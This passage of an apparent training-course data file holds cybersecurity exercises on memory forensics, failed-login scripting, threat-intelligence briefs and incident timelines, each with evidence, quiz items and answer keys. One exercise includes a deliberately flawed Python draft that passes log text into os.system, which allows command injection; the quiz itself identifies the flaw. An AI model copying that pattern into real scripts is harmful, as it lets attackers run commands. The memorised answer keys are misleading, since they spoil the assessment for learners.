          "Lesson 3: pstree shows parent and child, cmdline the arguments, netscan the connections with their owners, malfind the unbacked executable regions, and psscan finds process structures directly so it can show what pslist does not.",
      },
      {
        id: "signals",
        kind: "multi",
        lesson: 4,
        prompt: "Which findings together point to PID 3128 being a hollowed or injected process? Choose all that apply.",
        options: [
          { id: "parent", label: "Its parent is WINWORD.EXE, not services.exe" },
          { id: "path", label: "It runs from the user's Temp folder, not C:\\Windows\\System32" },
          { id: "mz", label: "malfind shows a private read-write-execute region that starts with an MZ header" },
          { id: "name", label: "Its name is svchost.exe" },
          { id: "other", label: "PID 808 is also an svchost.exe and is listening on port 135" },
          { id: "edge", label: "msedge.exe (PID 5120) also has an executable region" },
        ],
        answer: ["parent", "path", "mz"],
        explanation:
          "Lesson 4: an svchost.exe not started by services.exe, running from outside System32, with an executable region holding an MZ header, is a finding. The name alone proves nothing, PID 808 is a normal svchost, and the Edge region is covered in the next part.",
      },
      {
        id: "edge",
        kind: "single",
        lesson: 4,
        prompt: "malfind also lists msedge.exe (PID 5120): a read-write-execute region whose first bytes are machine code with no MZ header. Its parent is explorer.exe and it runs from its normal folder. What is the right call?",
        options: [
          { id: "a", label: "A lead, not a finding: browsers use executable memory for just-in-time compilation, and nothing else about it is wrong." },
          { id: "b", label: "Malware: every malfind result is an injected process." },
          { id: "c", label: "Dump it and run it on the analyst's normal workstation to see what it does." },
          { id: "d", label: "Ignore malfind completely, since it gives false alarms." },
        ],
        answer: "a",
        explanation:
          "Lesson 4: normal software such as browsers can use executable memory, so check the name, parent and surrounding evidence. One malfind hit alone is a lead. Dumped files are examined only in an isolated analysis environment.",
      },
      {
        id: "c2",
        kind: "single",
        lesson: 3,
        prompt: "What is the command and control address, and how do you know?",
        options: [
          { id: "a", label: "203.0.113.77:443, because netscan ties that connection to PID 3128, the process with the injection signs." },
          { id: "b", label: "198.51.100.20:443, because it is the first established connection listed." },
          { id: "c", label: "10.20.4.31, because it is the local address shown on every row." },
          { id: "d", label: "0.0.0.0:445, because it is listening for connections." },
        ],
        answer: "a",
        explanation:
          "Lesson 3: windows.netscan lists connections with the process that owns each. The connection owned by the suspect PID 3128 goes to 203.0.113.77:443. The Edge connection belongs to a process with no other signs, and 10.20.4.31 is the workstation itself.",
      },
      {
        id: "iocs",
        kind: "multi",
        lesson: 5,
        prompt: "How should the findings be turned into indicators for the rest of the company? Choose all that apply.",
        options: [
          { id: "context", label: "Write each indicator with its source (the plugin and PID), when it was seen and a confidence" },
          { id: "test", label: "Test the address against normal traffic before blocking it" },
          { id: "search", label: "Search other hosts' logs and endpoint data for each indicator and note every host that matches" },
          { id: "behaviour", label: "Add a detection for the behaviour: a Word process starting a program from a Temp folder that then connects outward" },
          { id: "net", label: "Block the whole 203.0.113.0/24 network at once" },
          { id: "hashonly", label: "Share only the file hash, since hashes are the strongest indicator" },
        ],
        answer: ["context", "test", "search", "behaviour"],
        explanation:
          "Lesson 5: record each indicator with its context, check before you block, search for it elsewhere, and detect the technique, not just one sample. A hash is precise but trivial for an attacker to change, and a whole network is far wider than the evidence supports.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "scripting-for-security-analysts",
    slug: "summarise-failed-logins-with-a-script",
    ticket: {
      id: "REQ-4038",
      title: "Summarise Failed Logins with a Script",
      priority: "Normal",
      from: "Tom Reyes, SOC Manager, Northwind Dental Group",
      request:
        "We exported failed sign-in logs from a web server and a Windows file server. Plan the scripts that count failures per account and per source address, and flag anything over 20 in an hour. Check the plan against the sample lines before anyone runs it on the full export.",
      requirements: [
        "Use the evidence on this page: the sample log lines, the draft script and the export notes.",
        "Complete all eight parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "sample",
        title: "Sample lines from auth.log (web01)",
        kind: "log",
        body:
          "Dec 17 03:12:01 web01 sshd[2211]: Failed password for invalid user admin from 203.0.113.50 port 51234 ssh2\nDec 17 03:12:04 web01 sshd[2213]: Failed password for root from 203.0.113.50 port 51240 ssh2\nDec 17 03:12:09 web01 sshd[2215]: Failed password for invalid user test from 203.0.113.50 port 51251 ssh2\nDec 17 03:40:15 web01 sshd[2301]: Accepted password for dana from 198.51.100.24 port 40222 ssh2\nDec 17 04:02:33 web01 sshd[2344]: Failed password for dana from 198.51.100.24 port 40310 ssh2",
      },
      {
        id: "draft",
        title: "Draft script from a colleague",
        kind: "note",
        body:
          "import re, os\nfrom collections import Counter\n\npattern = re.compile(r\"Failed password for (\\S+) from (\\S+)\")\ncounts = Counter()\nfor line in open(\"auth.log\").read().splitlines():\n    m = pattern.search(line)\n    if m:\n        counts[m.group(2)] += 1\n        os.system(\"echo \" + m.group(1) + \" >> users.txt\")\nprint(counts)\n",
      },
      {
        id: "notes",
        title: "Export notes",
        kind: "note",
        body:
          "- auth.log has about 2 million lines and is the only copy on web01.\n- The Windows export comes from the Security log of FS-02: event 4625 is a failed logon. The Properties array of 4625 holds the target account at index 5 and the source network address at index 19 (confirm on your system).\n- The question: which accounts and which addresses had more than 20 failed sign-ins in one hour?\n- Results will be pasted into a ticket and also sent to Finance as a CSV that they open in a spreadsheet.\n- Sign-in logs identify employees.",
      },
    ],
    parts: [
      {
        id: "why",
        kind: "single",
        lesson: 1,
        prompt: "Where should the first run of any script happen?",
        options: [
          { id: "a", label: "On the only copy of auth.log on web01, because it is the real data" },
          { id: "b", label: "On a copy of the export, using a small sample where you already know the answer, before the full file" },
          { id: "c", label: "Directly on the full export, then check the result afterwards" },
          { id: "d", label: "On the production server as an administrator, so it can read every file" },
        ],
        answer: "b",
        explanation:
          "Lesson 1: work on a copy, write down the question, and test on a small sample with a known answer. A script that has not been checked against lines read by hand can give a confident wrong result.",
      },
      {
        id: "tool",
        kind: "table",
        lesson: 1,
        prompt: "Pick the best tool for each job.",
        columns: ["Job", "Tool"],
        rows: [
          { id: "ssh", label: "A quick count of failed SSH sign-ins per address in auth.log on Linux", cells: [{ id: "ssh", column: "Tool" }] },
          { id: "evt", label: "Count event 4625 per account from the Security log of FS-02", cells: [{ id: "evt", column: "Tool" }] },
          { id: "hour", label: "Count failures per address and hour, report those over 20, and write a CSV", cells: [{ id: "hour", column: "Tool" }] },
        ],
        options: [
          { id: "bash", label: "Bash pipeline with grep, awk, sort and uniq -c" },
          { id: "ps", label: "PowerShell with Get-WinEvent and Group-Object" },
          { id: "py", label: "A Python script with a Counter" },
        ],
        answer: { ssh: "bash", evt: "ps", hour: "py" },
        explanation:
          "Lessons 1 to 3: Bash is everywhere on Linux and suits a quick filter and count, PowerShell is the native tool for Windows event logs, and Python handles the heavier job of per-hour thresholds and file output.",
      },
      {
        id: "pipeline",
        kind: "order",
        lesson: 2,
        prompt: "Put the stages of the Bash pipeline in order to count failed SSH sign-ins per address and show the top ten.",
        items: [
          { id: "uniq", label: "uniq -c to count each run of identical lines" },
          { id: "head", label: "head -10 to keep the ten largest" },
          { id: "grep", label: "grep 'Failed password' auth.log to keep failed sign-ins" },
          { id: "sortnr", label: "sort -nr to put the largest counts first" },
          { id: "awk", label: "awk to print the word after \"from\", the source address" },
          { id: "sort", label: "sort so identical addresses sit next to each other" },
        ],
        answer: ["grep", "awk", "sort", "uniq", "sortnr", "head"],
        explanation:
          "Lesson 2: filter, extract, count. uniq only counts neighbouring duplicates, so you must sort first; leaving that out gives many small counts instead of one total. Then sort the counts and keep the top ten.",
      },
      {
        id: "pspitfall",
        kind: "multi",
        lesson: 2,
        prompt: "Which statements about the PowerShell count of event 4625 are true? Choose all that apply.",
        options: [
          { id: "filter", label: "-FilterHashtable filters at the source, which is much faster than reading everything and filtering afterwards" },
          { id: "elev", label: "Reading the Security log needs an elevated session or an account allowed to read it" },
          { id: "index", label: "The Properties index must be confirmed on your own system, because it is easy to be off by one" },
          { id: "max", label: "-MaxEvents 5000 counts every failure in the log, however old" },
          { id: "text", label: "Group-Object works on text only, so you must convert the events to lines first" },
        ],
        answer: ["filter", "elev", "index"],
        explanation:
          "Lesson 2: filter at the source, run elevated, and check the field index. -MaxEvents returns only the newest events, so older failures are missed, and PowerShell passes objects, so Group-Object can group on a property directly.",
      },
      {
        id: "regex",
        kind: "single",
        lesson: 4,
        prompt: "Which pattern extracts the account and the address from all five sample lines, including the \"invalid user\" lines?",
        options: [
          { id: "a", label: "Failed password for (\\S+) from (\\S+)" },
          { id: "b", label: "Failed password for (?:invalid user )?(\\S+) from (\\d{1,3}(?:\\.\\d{1,3}){3})" },
          { id: "c", label: "Failed password for .* from .*" },
          { id: "d", label: "from (\\d+)" },
        ],
        answer: "b",
        explanation:
          "Lesson 4: the optional group (?:invalid user )? covers both line shapes, so group 1 is the account (admin, root, test, dana) and group 2 the address. Option a captures the word \"invalid\" as the account on the unknown-user lines, option c has no capture groups, and option d matches a single number, not an address. The IPv4 pattern matches only the shape of an address, so check validity afterwards if it matters.",
      },
      {
        id: "logic",
        kind: "order",
        lesson: 3,
        prompt: "Put the logic of the Python summary script in order.",
        items: [
          { id: "report", label: "Print every (address, hour) pair whose count is over the threshold of 20" },
          { id: "open", label: "Open the file with a stated encoding and read it one line at a time" },
          { id: "count", label: "Add one to the count for the (address, hour) pair" },
          { id: "match", label: "Match each line with the regular expression and skip lines that do not match" },
          { id: "stats", label: "Print the lines read and the lines matched" },
        ],
        answer: ["open", "match", "count", "stats", "report"],
        explanation:
          "Lesson 3: read, extract, summarise. Reading a line at a time works on files too large for memory, and printing lines read and matched shows a parser that silently skips half the file before you trust the totals. Keep the threshold in one named constant so a reviewer can see it.",
      },
      {
        id: "review",
        kind: "multi",
        lesson: 5,
        prompt: "What is wrong with the colleague's draft script? Choose all that apply.",
        options: [
          { id: "oscmd", label: "os.system builds a shell command from log text, so an account name containing shell symbols could run commands the attacker chose" },
          { id: "invalid", label: "The pattern has no \"invalid user\" form, so it captures the word \"invalid\" as the account and counts the wrong thing on unknown-user lines" },
          { id: "mem", label: "open(...).read() loads two million lines into memory, and the file is never closed with a with block" },
          { id: "hour", label: "It counts per address only, so it cannot flag more than 20 in one hour" },
          { id: "lib", label: "It imports the re module, which is not allowed on a security team" },
        ],
        answer: ["oscmd", "invalid", "mem", "hour"],
        explanation:
          "Lessons 3 to 5: log content is untrusted input, so never paste it into a command (use data structures, or subprocess.run with a list of arguments and no shell if you must call a program). The other faults are the pattern missing the invalid-user form, reading everything into memory, and no hour in the key. The re module is part of the standard library, which lesson 3 recommends using.",
      },
      {
        id: "output",
        kind: "multi",
        lesson: 5,
        prompt: "The results go into a ticket and into a CSV that Finance will open in a spreadsheet. Which handling is right? Choose all that apply.",
        options: [
          { id: "defang", label: "Defang addresses and URLs in the ticket, for example 203.0.113[.]50" },
          { id: "formula", label: "Prefix values that start with =, +, - or @ when writing the CSV, because a spreadsheet may run them as a formula" },
          { id: "secrets", label: "Read any credentials from the environment or a secrets store, never from the script" },
          { id: "people", label: "Share the results only with people who need them, because sign-in logs identify employees" },
          { id: "paste", label: "Paste real log lines into a public online regex tester to check the pattern" },
        ],
        answer: ["defang", "formula", "secrets", "people"],
        explanation:
          "Lesson 5: defang indicators so nobody clicks them, guard against CSV injection (an account name comes from outside and can start with =), keep secrets out of scripts, and treat data about real people carefully. Never paste real log data into a public site (lesson 4).",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "cyber-threat-intelligence-analysis",
    slug: "write-an-intelligence-brief-on-a-new-campaign",
    ticket: {
      id: "REQ-4036",
      title: "Write an Intelligence Brief on a New Campaign",
      priority: "Normal",
      from: "Dana Whitfield, Head of IT Security, Northwind Dental Group",
      request:
        "Two security vendors have published reports on a new phishing campaign and the board has asked whether it affects us. Analyse the reporting and our own telemetry, state how sure you are, and build the brief with recommended actions.",
      requirements: [
        "Use the evidence on this page: Dana's request, the two vendor reports and our own mail and proxy records.",
        "Complete all ten parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "request",
        title: "Dana's request",
        kind: "email",
        body:
          "Subject: New phishing campaign, are we affected?\n\nHi,\nThe board saw a news story about a phishing campaign and wants to know whether it is aimed at us. I need a one-page brief I can read in two minutes. The readers are me, the managing director and the SOC lead. Please tell me how sure you are, not only what you found.\nDana",
      },
      {
        id: "vendora",
        title: "Vendor A report (published 14 December, TLP:AMBER)",
        kind: "note",
        body:
          "Vendor A tracks the activity as cluster \"Silver Ledger\". Lure: an email headed \"Remittance advice\" with a link to a fake document-signing page on a newly registered domain (sign-docs-portal.example). Victims named in the report: 14 organisations, 11 of them healthcare providers. Infrastructure: sign-docs-portal.example hosted at 198.51.100.77. Technique: credential theft on the fake page, then a mailbox forwarding rule. Vendor A's confidence: moderate, from telemetry on its own customers.",
      },
      {
        id: "vendorb",
        title: "Vendor B report (published 16 December)",
        kind: "note",
        body:
          "Vendor B tracks \"Coral Heron\". It describes the same fake document-signing page and the same forwarding rule technique. Its sources section reads: \"Details of the lure and infrastructure taken from Vendor A's report of 14 December.\" Vendor B adds a guess that the group is state-backed, with no evidence given. Vendor B's confidence: high.",
      },
      {
        id: "telemetry",
        title: "Our own records (UTC)",
        kind: "log",
        body:
          "Mail gateway, 16 December: 3 delivered messages with the subject \"Remittance advice\" and a link to sign-docs-portal.example, sent to 3 billing staff (r.hall, t.singh, o.mensah). No other mailbox among 900 received it.\nWeb proxy: r.hall's laptop requested sign-docs-portal.example at 09:12 on 16 December. No requests from the other two.\nSign-in log: no unusual sign-in for r.hall since 09:12.\nMailbox rules: no new forwarding rules found on the three mailboxes.\nNot yet checked: whether the mail filter already blocks the domain.",
      },
    ],
    parts: [
      {
        id: "requirement",
        kind: "single",
        lesson: 1,
        prompt: "Which is the best intelligence requirement for this request?",
        options: [
          { id: "a", label: "Tell us about phishing threats" },
          { id: "b", label: "Does the Silver Ledger campaign target Northwind Dental Group, and what should we do in the next two weeks?" },
          { id: "c", label: "List every indicator that Vendor A and Vendor B published" },
          { id: "d", label: "Name the country behind the campaign" },
        ],
        answer: "b",
        explanation:
          "Lesson 1: a requirement is a specific question tied to a decision, answerable with the sources you have. \"Tell me about threats\" is not, and neither a list of indicators nor a country name helps Dana decide what to do.",
      },
      {
        id: "readers",
        kind: "table",
        lesson: 1,
        prompt: "Match each reader to what they need from the product.",
        columns: ["Reader", "Needs"],
        rows: [
          { id: "md", label: "The managing director", cells: [{ id: "md", column: "Needs" }] },
          { id: "soc", label: "The SOC lead", cells: [{ id: "soc", column: "Needs" }] },
          { id: "it", label: "The IT director", cells: [{ id: "it", column: "Needs" }] },
        ],
        options: [
          { id: "risk", label: "The business risk and a decision" },
          { id: "ind", label: "Indicators and detections" },
          { id: "patch", label: "Patch and configuration priorities" },
        ],
        answer: { md: "risk", soc: "ind", it: "patch" },
        explanation:
          "Lesson 1: an executive needs the business risk and a decision, a security operations lead needs indicators and detections, and an IT director needs priorities for patching and configuration.",
      },
      {
        id: "ach",
        kind: "table",
        lesson: 2,
        prompt: "Test the evidence against two hypotheses. H1: the campaign is aimed at healthcare billing staff, including ours. H2: it is broad phishing with no sector focus. For each piece of evidence, pick what it counts against.",
        columns: ["Counts against"],
        rows: [
          { id: "e3", label: "E3: both vendors say the lure links to a fake document-signing page", cells: [{ id: "e3", column: "Counts against" }] },
{ id: "e1", label: "E1: 11 of Vendor A's 14 named victims are healthcare providers", cells: [{ id: "e1", column: "Counts against" }] },
          { id: "e2", label: "E2: our gateway shows the lure sent only to 3 billing staff among 900 mailboxes", cells: [{ id: "e2", column: "Counts against" }] },
                  ],
        options: [
          { id: "h2", label: "H2 (broad, no focus)" },
          { id: "h1", label: "H1 (aimed at healthcare billing)" },
          { id: "none", label: "Neither: it fits both hypotheses" },
        ],
        answer: { e3: "none", e1: "h2", e2: "h2" },
        explanation:
          "Lesson 2: ACH looks for the hypothesis with the least evidence against it. Concentrated healthcare victims and a lure that reached only billing staff are hard to explain under H2, so they count against it. A fake signing page fits both hypotheses, and evidence that fits every hypothesis cannot help you choose between them.",
      },
      {
        id: "diamond",
        kind: "table",
        lesson: 2,
        prompt: "Place each fact on the Diamond Model.",
        columns: ["Diamond feature"],
        rows: [
          { id: "d1", label: "sign-docs-portal.example at 198.51.100.77", cells: [{ id: "d1", column: "Diamond feature" }] },
          { id: "d2", label: "The three billing staff at Northwind Dental Group", cells: [{ id: "d2", column: "Diamond feature" }] },
          { id: "d3", label: "Credential theft and a mailbox forwarding rule", cells: [{ id: "d3", column: "Diamond feature" }] },
        ],
        options: [
          { id: "infra", label: "Infrastructure" },
          { id: "victim", label: "Victim" },
          { id: "cap", label: "Capability" },
          { id: "adv", label: "Adversary" },
        ],
        answer: { d1: "infra", d2: "victim", d3: "cap" },
        explanation:
          "Lesson 2: the Diamond Model links adversary, capability, infrastructure and victim. A domain and its address are infrastructure, the recipients are victims, and the methods used are capability. The adversary stays an open question until the evidence supports a link; a Diamond organises facts and does not attribute them.",
      },
      {
        id: "confidence",
        kind: "single",
        lesson: 3,
        prompt: "How confident should the key judgement be, \"the campaign is likely aimed at healthcare billing staff, including ours\"?",
        options: [
          { id: "a", label: "High, because two vendors agree and one of them says high confidence" },
          { id: "b", label: "Moderate: Vendor B copied Vendor A, so the vendors are one source, but our own gateway log independently fits the judgement" },
          { id: "c", label: "Low, because no vendor named a country" },
          { id: "d", label: "No rating is needed because the evidence is clear" },
        ],
        answer: "b",
        explanation:
          "Lesson 3: high confidence needs several independent, reliable sources, and reports that all copy one original source do not count as independent. Our own telemetry is independent but small, so the judgement is moderate. Attribution to a country is not needed for the judgement.",
      },
      {
        id: "labels",
        kind: "table",
        lesson: 3,
        prompt: "Label each statement in the draft brief.",
        columns: ["Type"],
        rows: [
          { id: "s1", label: "Three billing staff received the \"Remittance advice\" email on 16 December", cells: [{ id: "s1", column: "Type" }] },
          { id: "s2", label: "It is likely that the campaign targets healthcare billing teams", cells: [{ id: "s2", column: "Type" }] },
          { id: "s3", label: "Vendor A's list of 14 victims is complete and correct", cells: [{ id: "s3", column: "Type" }] },
        ],
        options: [
          { id: "fact", label: "Fact" },
          { id: "assess", label: "Assessment" },
          { id: "assume", label: "Assumption" },
        ],
        answer: { s1: "fact", s2: "assess", s3: "assume" },
        explanation:
          "Lesson 3: a fact is observed (our gateway log), an assessment is your judgement (\"likely\", with a confidence), and an assumption is accepted without proof and should be stated. We cannot verify Vendor A's customer telemetry, so treating its list as correct is an assumption.",
      },
      {
        id: "wording",
        kind: "single",
        lesson: 3,
        prompt: "Which wording is best for the key judgement?",
        options: [
          { id: "a", label: "Staff may possibly receive phishing emails." },
          { id: "b", label: "We assess it is likely that more billing staff will receive the lure in the next month. Confidence: moderate. Two vendors and our own gateway agree on the lure, but the vendors share one source." },
          { id: "c", label: "The campaign is certainly run by a state-backed group and will hit us." },
          { id: "d", label: "Further analysis is needed." },
        ],
        answer: "b",
        explanation:
          "Lesson 3: use agreed likelihood words, give the confidence separately with its reason, and avoid \"may\" and \"possibly\", which tell the reader nothing because anything could happen. Vendor B's state-backed claim has no evidence behind it.",
      },
      {
        id: "cluster",
        kind: "multi",
        lesson: 4,
        prompt: "Vendor A calls the activity Silver Ledger and Vendor B calls it Coral Heron. How do you handle the names and the profile? Choose all that apply.",
        options: [
          { id: "overlap", label: "Record the overlap (the lure, the page and the forwarding rule) and any differences, and note that the link between the names is uncertain" },
          { id: "attack", label: "Check the ATT&CK group pages for known aliases before treating the names as one group" },
          { id: "ttp", label: "Build the profile around the techniques, which change slowly, as well as the domain and address, which expire quickly" },
          { id: "merge", label: "Merge the two profiles now because the lures look the same" },
          { id: "country", label: "Name a country in the brief so the board sees a clear answer" },
        ],
        answer: ["overlap", "attack", "ttp"],
        explanation:
          "Lesson 4: do not assume two names mean one group without a source explaining the overlap, and use public mappings such as the MITRE ATT&CK group pages for aliases. TTPs make the best basis for detection. Naming a country on weak evidence can send leaders to the wrong response.",
      },
      {
        id: "structure",
        kind: "order",
        lesson: 5,
        prompt: "Put the sections of the brief in order.",
        items: [
          { id: "know", label: "What we know: the evidence" },
          { id: "actions", label: "Recommended actions, with owners and a review date" },
          { id: "dont", label: "What we do not know" },
          { id: "bluf", label: "Key judgement with confidence, and the action needed (bottom line up front)" },
          { id: "why", label: "Why it matters to us" },
          { id: "sources", label: "Sources and the handling label" },
        ],
        answer: ["bluf", "why", "know", "dont", "actions", "sources"],
        explanation:
          "Lesson 5: put the key judgement and the action first so a reader can stop after the first paragraph and still act, then why it matters, what we know, what we do not know, the actions with owners and a review date, and the sources and handling label.",
      },
      {
        id: "actions",
        kind: "multi",
        lesson: 5,
        prompt: "Which recommended actions are proportionate and tied to a finding? Choose all that apply.",
        options: [
          { id: "block", label: "Block sign-docs-portal.example at the mail gateway and web proxy, and check whether the filter already blocked it" },
          { id: "ask", label: "Ask r.hall (who visited the page at 09:12 UTC) whether credentials were entered, and review that account's sign-ins and mailbox rules" },
          { id: "brief", label: "Brief the billing team and the help desk about the lure" },
          { id: "detect", label: "Ask the detection engineers to cover the forwarding-rule technique" },
          { id: "shut", label: "Shut down company email until the campaign ends" },
          { id: "names", label: "Publish the three recipients' names to all staff" },
        ],
        answer: ["block", "ask", "brief", "detect"],
        explanation:
          "Lesson 5: recommend specific, proportionate actions, each linked to the finding that justifies it: a block for the infrastructure, a check on the one user who reached the page, awareness for the targeted group and a detection for the technique. Shutting down email is out of proportion, and naming people is unnecessary exposure.",
      },
      {
        id: "tlp",
        kind: "single",
        lesson: 5,
        prompt: "Vendor A's report is labelled TLP:AMBER. Who may receive the brief that quotes it?",
        options: [
          { id: "a", label: "Anyone: post it on the public website to warn other practices" },
          { id: "b", label: "Only the people in our organisation who need it to act on it, and no wider unless the label allows" },
          { id: "c", label: "Nobody, not even Dana" },
          { id: "d", label: "Every dental practice in the region by email" },
        ],
        answer: "b",
        explanation:
          "Lesson 5: the Traffic Light Protocol label controls sharing and you must respect it on any report you receive. TLP:AMBER limits spreading to those within your organisation (and its clients) who need to know in order to act, and posting it publicly breaks the label. Mark the brief with the handling label too.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "forensic-timelines-and-reporting",
    slug: "reconstruct-an-incident-timeline",
    ticket: {
      id: "REQ-4061",
      title: "Reconstruct an Incident Timeline",
      priority: "High",
      from: "Helen Cho, Managing Director",
      request:
        "Turn evidence from the firewall, server and laptop into one clear timeline and a management report. The incident is contained; I need to know what happened and why it was possible.",
      requirements: [
        "Use the evidence on this page: Helen's note, the three log excerpts and the system clock check.",
        "Complete all seven parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Helen's note",
        kind: "email",
        body:
          "Subject: What happened on the file server?\n\nHi,\nLast week the file server logged a bulk copy of the finance share, and IT has since reset a lot of passwords. The board wants one account of what happened: when it started, how they got in, what they reached and how it was stopped. I have three exports from IT: the VPN firewall, the file server and a finance laptop. I do not need jargon. I need to know why this was possible so we can stop it happening again.\nThanks, Helen",
      },
      {
        id: "clocks",
        title: "System clock check",
        kind: "table",
        body:
          "Source | Time zone in the log | Clock check against the trusted time server\nVPN firewall (fw-01) | UTC | Correct\nFile server (fs-01) | UTC | Correct\nFinance laptop (ws-017) | US Eastern, UTC-5 | Correct once the zone is converted",
      },
      {
        id: "fw",
        title: "VPN firewall log (fw-01, UTC)",
        kind: "log",
        body:
          "2026-03-02 07:58:12  vpn  user=j.rivera  result=FAILED   src=203.0.113.50\n2026-03-02 07:58:31  vpn  user=j.rivera  result=FAILED   src=203.0.113.50\n2026-03-02 07:59:02  vpn  user=j.rivera  result=FAILED   src=203.0.113.50\n2026-03-02 08:14:09  vpn  user=j.rivera  result=SUCCESS  src=203.0.113.50  mfa=none\n2026-03-02 08:15:30  vpn  user=j.rivera  result=SUCCESS  src=198.51.100.7   mfa=push   (the employee's normal home address)",
      },
      {
        id: "laptop",
        title: "Finance laptop event log (ws-017, US Eastern, UTC-5)",
        kind: "log",
        body:
          "2026-03-02 03:21:44  Security 4624  logon type 10 (remote)  account=j.rivera  source=10.8.0.14\n2026-03-02 03:29:10  Security 4688  process created  C:\\Windows\\System32\\cmd.exe  parent=explorer.exe\n2026-03-02 03:33:02  Security 4688  process created  copy of share contents to a staging folder",
      },
      {
        id: "server",
        title: "File server log (fs-01, UTC)",
        kind: "log",
        body:
          "2026-03-02 08:36:20  Security 4624  logon  account=j.rivera  source=10.8.0.14\n2026-03-02 08:41:55  Security 5145  share access  \\\\fs-01\\finance  account=j.rivera  files=1,284 read\n2026-03-02 09:05:00  Security 1102  The audit log was cleared  account=j.rivera\n2026-03-02 09:20:11  fw-01 admin  vpn session for j.rivera disconnected by the security team",
      },
    ],
    parts: [
      {
        id: "why",
        kind: "single",
        lesson: 1,
        prompt: "Helen asks why you are building a timeline instead of just reading each log. What is the best answer?",
        options: [
          { id: "a", label: "Logs are only a backup of the interviews, so the timeline is mostly a formality" },
          { id: "b", label: "One ordered list from several sources shows when it started, how they got in, how far they went and how long they were present before detection" },
          { id: "c", label: "A timeline proves who is to blame, so the person responsible can be named in the report" },
          { id: "d", label: "A timeline is only needed after the logs have rotated out, to replace them" },
        ],
        answer: "b",
        explanation:
          "Lesson 1: a single log line rarely tells a story. A timeline turns scattered facts into an account you can check, and shows dwell time, the gap between the first malicious activity and detection. It is built from logs, not from memory, and it is about the system, not blame.",
      },
      {
        id: "sources",
        kind: "multi",
        lesson: 2,
        prompt: "Before analysing, which steps protect the evidence and the quality of the timeline? Choose all that apply.",
        options: [
          { id: "copy", label: "Export read-only copies of the logs and work on the copies" },
          { id: "hash", label: "Record a hash of each file, who collected it and when" },
          { id: "window", label: "Pull the same time window from every source, starting a little before the first alert" },
          { id: "alertonly", label: "Collect logs only from the machine that raised the alert" },
          { id: "open", label: "Open the original log files on the server and sort them in place" },
        ],
        answer: ["copy", "hash", "window"],
        explanation:
          "Lesson 2: preserve before you analyse, keep a chain of custody, and pull the same window from every source, because the real start is usually earlier than the first alert. Collecting from only one machine misses the story, and working on originals can change them.",
      },
      {
        id: "utc",
        kind: "table",
        lesson: 3,
        prompt: "The laptop log is in US Eastern time (UTC-5). Convert each laptop event to UTC so it can be sorted with the other sources.",
        columns: ["Laptop event (local time)", "UTC time"],
        rows: [
          { id: "logon", label: "03:21:44 logon type 10 (remote) as j.rivera", cells: [{ id: "logon", column: "UTC time" }] },
          { id: "cmd", label: "03:29:10 cmd.exe started", cells: [{ id: "cmd", column: "UTC time" }] },
          { id: "copy", label: "03:33:02 copy of the share contents to a staging folder", cells: [{ id: "copy", column: "UTC time" }] },
        ],
        options: [
          { id: "t0821", label: "08:21:44" },
          { id: "t0829", label: "08:29:10" },
          { id: "t0833", label: "08:33:02" },
          { id: "t2221", label: "22:21:44" },
          { id: "t0121", label: "01:21:44" },
        ],
        answer: { logon: "t0821", cmd: "t0829", copy: "t0833" },
        explanation:
          "Lesson 3: normalise time first. UTC-5 means UTC is five hours later, so 03:21:44 local is 08:21:44 UTC. Sorting a mix of local times and UTC would have put the laptop events at 03:xx, before the VPN login, and broken the story.",
      },
      {
        id: "order",
        kind: "order",
        lesson: 3,
        prompt: "Put these confirmed events in the correct order, using UTC.",
        items: [
          { id: "clear", label: "09:05:00 Audit log cleared on the file server (event 1102)" },
          { id: "success", label: "08:14:09 VPN login succeeds from 203.0.113.50 with no MFA" },
          { id: "fails", label: "07:58 Three failed VPN logins for j.rivera from 203.0.113.50" },
          { id: "read", label: "08:41:55 1,284 files read from the finance share" },
          { id: "stop", label: "09:20:11 Security team disconnects the VPN session" },
          { id: "lap", label: "08:21:44 Remote logon to the finance laptop (UTC)" },
        ],
        answer: ["fails", "success", "lap", "read", "clear", "stop"],
        explanation:
          "Lesson 3: sort by time once every source is in UTC. The burst of failures is the earliest clue, and ignoring failed events is a common mistake. The cleared audit log is also evidence: gaps and cleared logs are worth noting.",
      },
      {
        id: "pivot",
        kind: "single",
        lesson: 3,
        prompt: "Which fact links the VPN login to the activity on the file server?",
        options: [
          { id: "a", label: "Both happened on the same day, so they must be related" },
          { id: "b", label: "The account j.rivera and the internal address 10.8.0.14 appear in the laptop and file server logs after the VPN session starts" },
          { id: "c", label: "The VPN login and the laptop logon are close in time, which is proof by itself" },
          { id: "d", label: "The home address 198.51.100.7 appears in the file server log" },
        ],
        answer: "b",
        explanation:
          "Lesson 3: correlation links events using shared fields such as an account, a host or an address. Two events being close in time is not proof of a link by itself, so look for the shared field. The 198.51.100.7 login is the employee's normal address: a second, separate use of the account that must also be checked.",
      },
      {
        id: "root",
        kind: "single",
        lesson: 4,
        prompt: "Which is the best root cause statement for the report?",
        options: [
          { id: "a", label: "J. Rivera made a mistake and should have noticed the login" },
          { id: "b", label: "The attacker was very skilled and nothing could have stopped them" },
          { id: "c", label: "A VPN account was used from an unfamiliar address with no MFA required after repeated failed logins, and nothing alerted on that pattern, so the intruder reached the finance share" },
          { id: "d", label: "The file server logs were cleared, so the cause cannot be known" },
        ],
        answer: "c",
        explanation:
          "Lesson 4: the root cause is the weakness without which the incident would not have happened, written as a clear sentence with the evidence behind it. It is about systems, not individuals, and it avoids both blame and 'nothing could be done'. The cleared log is a limitation to state, not the end of the analysis.",
      },
      {
        id: "report",
        kind: "table",
        lesson: 5,
        prompt: "Decide which report each item belongs in.",
        columns: ["Item", "Belongs in"],
        rows: [
          { id: "ioc", label: "Defanged indicators such as 203[.]0[.]113[.]50 and the account name", cells: [{ id: "ioc", column: "Belongs in" }] },
          { id: "impact", label: "Plain-language business impact and the decision needed on the MFA budget", cells: [{ id: "impact", column: "Belongs in" }] },
          { id: "evid", label: "Timeline rows with a source for each event", cells: [{ id: "evid", column: "Belongs in" }] },
          { id: "limits", label: "A note that the cleared audit log limits what can be proved", cells: [{ id: "limits", column: "Belongs in" }] },
        ],
        options: [
          { id: "tech", label: "Technical report" },
          { id: "exec", label: "Executive report" },
